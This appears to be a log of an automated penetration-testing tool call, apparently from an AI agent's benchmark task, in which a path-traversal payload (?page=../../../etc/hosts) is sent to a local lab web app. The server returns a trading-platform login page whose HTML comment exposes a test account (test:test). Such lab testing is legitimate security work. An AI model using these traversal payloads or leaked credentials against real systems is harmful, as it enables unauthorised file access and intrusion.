# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: check_path_traversal_via_page
- **Call ID**: 3KSfVinSYBunIDHXHaOs0wygBqJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32786/?page=../../../etc/hosts
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32786/?page=../../../etc/hosts)
[info] request packet (194 bytes):
GET /?page=../../../etc/hosts HTTP/1.1
Host: 127.0.0.1:32786
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32786 is open
[info] dns: 119ns, connect: 192.444µs, server: 4.413874ms, total: 15.852514ms
[info] response: HTTP/1.1 200 OK (body size: 1184)
[info] response packet [size:1423] saved to /home/djx/yakit-projects/temp/http-response-2679249351.txt
[info] response packet (1423 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 14:25:15 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 1184

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login - Trading Platform</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #2c3e50;
            color: #ffffff;
        }
        .card {
            background-color: #34495e;
            color: #ffffff;
        }
    </style>
</head>
<body>
    <div class="container mt-5">
        <div class="row justify-content-center">
            <div class="col-md-6">
                <h2 class="text-center mb-4">Trading Platform</h2>
                
                <form method="POST">
                    <div class="form-group">
                        <label for="username">Username</label>
                        <input type="text" class="form-control" id="username" name="username" required>
                    </div>
                    <button type="submit" class="btn btn-success btn-block">Login</button>
                </form>
            </div>
        </div>
    </div>
</body>
</html>
``````````

## STDERR

(empty)
